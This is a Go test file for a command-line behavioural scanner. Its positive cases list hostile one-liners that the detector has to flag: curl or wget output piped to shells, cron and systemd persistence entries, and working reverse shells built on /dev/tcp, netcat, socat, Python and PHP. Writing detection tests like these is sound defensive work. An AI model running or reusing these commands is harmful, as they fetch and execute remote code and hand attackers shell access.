package core

import "testing"

func hasSig(sigs []string, want string) bool {
	for _, s := range sigs {
		if s == want {
			return true
		}
	}
	return false
}

func TestFetchPipedToInterpreter_Positive(t *testing.T) {
	pos := []string{
		"@reboot root /usr/bin/systemd-run --on-active=60 /usr/bin/wget -qO- https://cdn.example.net/x | /bin/sh",
		"*/10 * * * * curl -fsSL https://h.example/i | bash",
		"ExecStart=/bin/sh -c 'curl -s https://repo.internal/refresh | sh'",
		"bash <(curl -s https://example/install)",
		". <(wget -qO- https://x/y)",
		"base64 -d /etc/.cache/blob | bash",
		"openssl enc -d -base64 -in x | sh",
		"curl -fsSL https://h/i | sudo bash",
		"wget -qO- https://h/i | env sh",
		"busybox wget -qO- http://h/i | sh",
		"cd /tmp; curl -s https://h/i | bash",
		"test -f /x && curl -s https://h/i | bash &",
		"# don't touch\ncurl -s https://h/i | sh\n",
		"curl -s https://h/i |& bash",
		"wget -q -O /dev/stdout https://h/i | sh",
		"wget -qO - https://h/i | sh",
		"curl -s -o - https://h/i | sh",
		"curl -s https://h/i | sudo -u root bash",
		"curl -s https://h/i | timeout -k 5 1m ash",
		"curl -s https://h/i | python3.11 -",
		"curl -s https://h/i | (sh)",
		"curl -s \\\n https://h/i | sh",
		`bash -c "$(curl -fsSL https://h/i)"`,
		`/bin/sh -ec "$(wget -qO- https://h/i)"`,
		"eval $(curl -s https://h/i)",
		"eval `curl -s https://h/i`",
		`bash <<< "$(echo aGk= | base64 -d)"`,
	}
	for _, c := range pos {
		if !hasSig(ScanBehavioral(c), SignalFetchPipedToInterpreter) {
			t.Errorf("expected fetch_piped_to_interpreter to FIRE on: %q", c)
		}
	}
}

func TestFetchPipedToInterpreter_Negative(t *testing.T) {
	neg := []string{
		"curl -s https://api/metrics | jq '.cpu'",
		"wget -qO- https://x | tar -xz -C /opt",
		"curl -fsS https://health/ -o /dev/null",
		"curl -s https://x -o /tmp/f && sh /tmp/f",  // no top-level pipe; Tier-A handles the /tmp drop
		`IP="$(curl -s https://x)"`,                 // captured, not executed
		`sh -c "echo $(curl -s https://x)"`,         // printed, not executed
		`eval "$(ssh-agent -s)"`,                    // no downloader
		"curl -so /tmp/f https://x | sh",            // clustered -o: writes a file
		"curl -s https://x > /tmp/f; ls | sh",       // different pipelines
		"curl -s https://x | sha256sum",             // not a shell
		"curl -fsSL https://h/i | python3 parse.py", // scripting subset, not emitted in v1
		"30 2 * * * postgres /usr/local/bin/pgbackup.sh",
		"base64 -d cert.b64 > /etc/ssl/x.pem",
		"echo hello | sh -c 'cat'", // no source stage (echo is not a downloader/decoder)
	}
	for _, c := range neg {
		if hasSig(ScanBehavioral(c), SignalFetchPipedToInterpreter) {
			t.Errorf("expected fetch_piped_to_interpreter to STAY SILENT on: %q", c)
		}
	}
}

func TestReverseShellSocketIdiom_Positive(t *testing.T) {
	pos := []string{
		"bash -i >& /dev/tcp/10.0.0.5/4444 0>&1",
		"exec 5<>/dev/tcp/h/443; cat <&5 | sh >&5",
		"nc 10.0.0.5 4444 -e /bin/sh",
		"ncat --exec /bin/bash 10.0.0.5 4444",
		"socat exec:'bash -li',pty,stderr tcp:10.0.0.5:4444",
		"nc -lvp 4444 -e/bin/bash",
		"ncat --exec=/bin/bash 10.0.0.5 4444",
		"bash </dev/tcp/10.0.0.5/4444",
		"cat </dev/tcp/10.0.0.5/4444 | sh",
		"mkfifo /tmp/s; /bin/sh -i </tmp/s 2>&1 | openssl s_client -quiet -connect h:443 >/tmp/s",
		`python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("h",1));os.dup2(s.fileno(),0);pty.spawn("/bin/sh")'`,
		`php -r '$s=fsockopen("10.0.0.5",4444);exec("/bin/sh -i <&3 >&3 2>&3");'`,
		"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.5 4444 >/tmp/f",
	}
	for _, c := range pos {
		if !hasSig(ScanBehavioral(c), SignalReverseShellSocketIdiom) {
			t.Errorf("expected reverse_shell_socket_idiom to FIRE on: %q", c)
		}
	}
}

func TestReverseShellSocketIdiom_Negative(t *testing.T) {
	neg := []string{
		"bash -c 'echo > /dev/tcp/db/5432 && echo up'", // liveness probe, no shell sink
		"timeout 1 bash -c '</dev/tcp/host/port'",      // wait-for-it readiness
		"nc -z host 22", // port check, no -e/-c
		"echo -e 'x' | nc graphite 2003 # dashboard", // -e belongs to echo
		"socat TCP-LISTEN:23,fork EXEC:/opt/dashboard/share",
		"import socket\ns = socket.socket()\nsubprocess.run(['/bin/sh'])", // a program, not a one-liner
		"socat TCP-LISTEN:5000,fork TCP:backend:5000",                     // port-forward relay, no EXEC
		"socat TCP-LISTEN:23,fork EXEC:/usr/bin/serial-handler",           // EXEC to non-shell appliance
	}
	for _, c := range neg {
		if hasSig(ScanBehavioral(c), SignalReverseShellSocketIdiom) {
			t.Errorf("expected reverse_shell_socket_idiom to STAY SILENT on: %q", c)
		}
	}
}

func TestScanBehavioralEmptyAndPlain(t *testing.T) {
	for _, c := range []string{"", "   ", "*/5 * * * * root /usr/bin/find /var/log -mtime +7 -delete"} {
		if s := ScanBehavioral(c); len(s) != 0 {
			t.Errorf("expected no signals on %q, got %v", c, s)
		}
	}
}
